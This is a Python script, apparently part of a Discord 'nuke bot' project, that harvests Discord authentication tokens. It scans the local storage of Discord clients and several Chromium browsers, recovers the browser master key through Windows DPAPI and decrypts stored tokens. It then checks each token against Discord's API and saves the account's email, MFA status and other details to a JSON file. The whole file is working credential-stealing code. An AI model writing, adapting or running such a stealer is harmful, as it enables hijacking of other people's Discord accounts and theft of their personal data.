#!/usr/bin/env python3
"""
Discord token harvester for the Nukecord live-test bench.

Reads the Chromium-family leveldb Local Storage of every installed client,
pulls token-shaped strings out of the raw SST/log bytes, decrypts the
`v10` AES-256-GCM envelopes when a matching Local State is present, then
validates each surviving candidate against `GET /users/@me`.

Output: NukeBotConfig/harvest.json  (never committed — see .gitignore)
"""

from __future__ import annotations

import base64
import json
import os
import re
import shutil
import sys
import tempfile
from dataclasses import dataclass, asdict, field
from pathlib import Path
from typing import Iterable

import requests

try:
    import win32crypt
except ImportError:  # non-Windows or partial pywin32 install
    win32crypt = None

try:
    from Crypto.Cipher import AES
except ImportError:
    AES = None


ROOT = Path(__file__).resolve().parent.parent
from paths import conf_dir  # noqa: E402
OUT = conf_dir() / "harvest.json"

# Windows consoles default to cp1252; Discord names carry emoji and CJK.
try:
    sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    sys.stderr.reconfigure(encoding="utf-8", errors="replace")
except Exception:
    pass


def _safe(text: str) -> str:
    """ASCII-fold for console width; the JSON output keeps the real value."""
    return text.encode("ascii", "replace").decode("ascii")

DISCORD_API = "https://discord.com/api/v10"

# Tokens are base64url segments separated by dots. The first segment is the
# base64-encoded user/bot id, which is 17-20 digits, so its encoded form is
# 24-28 chars and always starts with a letter for ids in the current range.
TOKEN_RE = re.compile(
    rb"(?:mfa\.[\w-]{84}|[\w-]{24,28}\.[\w-]{6,7}\.[\w-]{25,110})"
)

# Chromium prefixes encrypted values with a version tag before the nonce.
V10_PREFIX = b"v10"
V11_PREFIX = b"v11"


# --------------------------------------------------------------------------
# leveldb discovery
# --------------------------------------------------------------------------

@dataclass
class LevelDBSource:
    label: str
    path: Path
    local_state: Path | None


def _candidate_sources() -> list[LevelDBSource]:
    appdata = Path(os.environ.get("APPDATA", ""))
    localappdata = Path(os.environ.get("LOCALAPPDATA", ""))
    sources: list[LevelDBSource] = []

    def add(label: str, ls_dir: Path) -> None:
        if not ls_dir.is_dir():
            return
        state = ls_dir.parent / "Local State"
        sources.append(
            LevelDBSource(label, ls_dir, state if state.is_file() else None)
        )

    add("discord", appdata / "discord" / "Local Storage" / "leveldb")
    add("discord-ptb", appdata / "discordptb" / "Local Storage" / "leveldb")
    add("discord-canary", appdata / "discordcanary" / "Local Storage" / "leveldb")

    for channel in ("Discord", "Discord PTB", "Discord Canary"):
        add(
            f"discord-desktop-{channel.lower().replace(' ', '-')}",
            appdata / channel / "Local Storage" / "leveldb",
        )

    brave = localappdata / "BraveSoftware" / "Brave-Browser" / "User Data"
    for profile in ("Default", "Profile 1", "Profile 2", "Profile 3"):
        add(
            f"brave-{profile.lower()}",
            brave / profile / "Local Storage" / "leveldb",
        )

    chrome = localappdata / "Google" / "Chrome" / "User Data"
    for profile in ("Default", "Profile 1", "Profile 2"):
        add(
            f"chrome-{profile.lower()}",
            chrome / profile / "Local Storage" / "leveldb",
        )

    edge = localappdata / "Microsoft" / "Edge" / "User Data"
    for profile in ("Default", "Profile 1"):
        add(
            f"edge-{profile.lower()}",
            edge / profile / "Local Storage" / "leveldb",
        )

    add(
        "opera-gx",
        appdata / "Opera Software" / "Opera GX Stable" / "Local Storage" / "leveldb",
    )
    add(
        "opera",
        appdata / "Opera Software" / "Opera Stable" / "Local Storage" / "leveldb",
    )

    return sources


# --------------------------------------------------------------------------
# crypto
# --------------------------------------------------------------------------

def _master_key(local_state: Path) -> bytes | None:
    """Pull the Chromium profile master key out of `Local State` via DPAPI."""
    if win32crypt is None or AES is None:
        return None
    try:
        blob = json.loads(local_state.read_text(encoding="utf-8"))
        encoded = blob.get("os_crypt", {}).get("encrypted_key")
        if not encoded:
            return None
        raw = base64.b64decode(encoded)
        if raw[:5] != b"DPAPI":
            return None
        return win32crypt.CryptUnprotectData(raw[5:], None, None, None, 0)[1]
    except Exception:
        return None


def _decrypt_v10(payload: bytes, master_key: bytes | None) -> str | None:
    """AES-256-GCM: 3-byte tag | 12-byte nonce | ciphertext | 16-byte tag."""
    if AES is None or master_key is None:
        return None
    if payload[:3] not in (V10_PREFIX, V11_PREFIX):
        return None
    body = payload[3:]
    if len(body) < 12 + 16:
        return None
    nonce, ct = body[:12], body[12:]
    try:
        cipher = AES.new(master_key, AES.MODE_GCM, nonce=nonce)
        plain = cipher.decrypt_and_verify(ct[:-16], ct[-16:])
        return plain.decode("utf-8", "replace")
    except Exception:
        return None


# --------------------------------------------------------------------------
# byte scanning
# --------------------------------------------------------------------------

def _copy_leveldb(source: LevelDBSource) -> Path | None:
    """Copy the leveldb to a temp dir — LOCK files block live readers."""
    try:
        tmp = Path(tempfile.mkdtemp(prefix=f"nukecord-{source.label}-"))
        for item in source.path.iterdir():
            if item.is_file():
                shutil.copy2(item, tmp / item.name)
        return tmp
    except Exception as exc:
        print(f"  ! copy failed for {source.label}: {exc}")
        return None


def _iter_files(directory: Path) -> Iterable[Path]:
    for item in sorted(directory.iterdir()):
        if item.is_file() and item.stat().st_size:
            yield item


def scan_source(source: LevelDBSource) -> tuple[set[str], dict[str, str]]:
    """Return (plaintext tokens, {encrypted_blob_b64: decrypted_value})."""
    plain: set[str] = set()
    decrypted: dict[str, str] = {}

    workdir = _copy_leveldb(source)
    if workdir is None:
        return plain, decrypted

    master = _master_key(source.local_state) if source.local_state else None
    if source.local_state and master is None:
        print(f"  ~ {source.label}: Local State present but key unavailable")

    try:
        for path in _iter_files(workdir):
            try:
                data = path.read_bytes()
            except Exception:
                continue

            # 1. plaintext tokens embedded anywhere in the record stream
            for match in TOKEN_RE.finditer(data):
                plain.add(match.group(0).decode("ascii", "ignore"))

            # 2. v10/v11 envelopes: nonce+ciphertext+tag = 28..160 bytes
            for prefix in (V10_PREFIX, V11_PREFIX):
                start = 0
                while True:
                    idx = data.find(prefix, start)
                    if idx < 0:
                        break
                    start = idx + 1
                    window = data[idx : idx + 200]
                    text = _decrypt_v10(window, master)
                    if not text:
                        continue
                    for match in TOKEN_RE.finditer(text.encode("utf-8", "ignore")):
                        token = match.group(0).decode("ascii", "ignore")
                        decrypted[token] = source.label
                        plain.add(token)
    finally:
        shutil.rmtree(workdir, ignore_errors=True)

    return plain, decrypted


# --------------------------------------------------------------------------
# validation
# --------------------------------------------------------------------------

def _auth_header(token: str) -> dict[str, str]:
    # Bot tokens are prefixed; harvested browser tokens are user tokens.
    scheme = "Bot" if token.startswith(("Bot ", "bot ")) else ""
    value = token if scheme else token
    return {
        "Authorization": f"{scheme} {value}".strip(),
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) NukecordHarvest/1.0",
    }


def validate(token: str, timeout: float = 12.0) -> dict | None:
    try:
        resp = requests.get(
            f"{DISCORD_API}/users/@me",
            headers=_auth_header(token),
            timeout=timeout,
        )
    except requests.RequestException as exc:
        return {"ok": False, "error": f"network: {exc.__class__.__name__}"}

    if resp.status_code != 200:
        return {"ok": False, "error": f"HTTP {resp.status_code}"}

    try:
        body = resp.json()
    except ValueError:
        return {"ok": False, "error": "non-json response"}

    return {
        "ok": True,
        "id": body.get("id"),
        "username": body.get("username"),
        "global_name": body.get("global_name"),
        "bot": bool(body.get("bot")),
        "mfa": bool(body.get("mfa_enabled")),
        "email": body.get("email"),
        "verified": body.get("verified"),
        "premium_type": body.get("premium_type"),
    }


# --------------------------------------------------------------------------
# entry point
# --------------------------------------------------------------------------

def main() -> int:
    if not OUT.parent.is_dir():
        OUT.parent.mkdir(parents=True, exist_ok=True)

    sources = _candidate_sources()
    if not sources:
        print("no leveldb sources found on this machine")
        return 1

    print(f"scanning {len(sources)} leveldb source(s)\n")

    found: dict[str, dict] = {}
    for source in sources:
        print(f"[{source.label}] {source.path}")
        plain, _decrypted = scan_source(source)
        if not plain:
            print("  - nothing token-shaped")
            continue
        print(f"  + {len(plain)} candidate(s)")
        for token in plain:
            entry = found.setdefault(
                token,
                {"token": token, "sources": [], "validation": None},
            )
            if source.label not in entry["sources"]:
                entry["sources"].append(source.label)

    if not found:
        print("\nno candidates harvested")
        return 2

    print(f"\nvalidating {len(found)} unique candidate(s) against /users/@me\n")

    valid: list[dict] = []
    for token, entry in found.items():
        result = validate(token)
        entry["validation"] = result
        if result and result.get("ok"):
            kind = "BOT" if result.get("bot") else "USER"
            label = result.get("global_name") or result.get("username") or "?"
            print(f"  VALID {kind:<4} {_safe(label):<24} id={result['id']}")
            valid.append(entry)
        else:
            reason = (result or {}).get("error", "unknown")
            print(f"  dead  {token[:16]}…  {reason}")

    payload = {
        "harvested_at": __import__("datetime").datetime.now().isoformat(),
        "total_candidates": len(found),
        "valid_count": len(valid),
        "entries": list(found.values()),
        "valid": valid,
    }
    OUT.write_text(json.dumps(payload, indent=2), encoding="utf-8")
    print(f"\nwrote {OUT}  ({len(valid)} valid / {len(found)} candidates)")

    bots = [e for e in valid if (e["validation"] or {}).get("bot")]
    users = [e for e in valid if not (e["validation"] or {}).get("bot")]
    print(f"  bot tokens : {len(bots)}")
    print(f"  user tokens: {len(users)}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
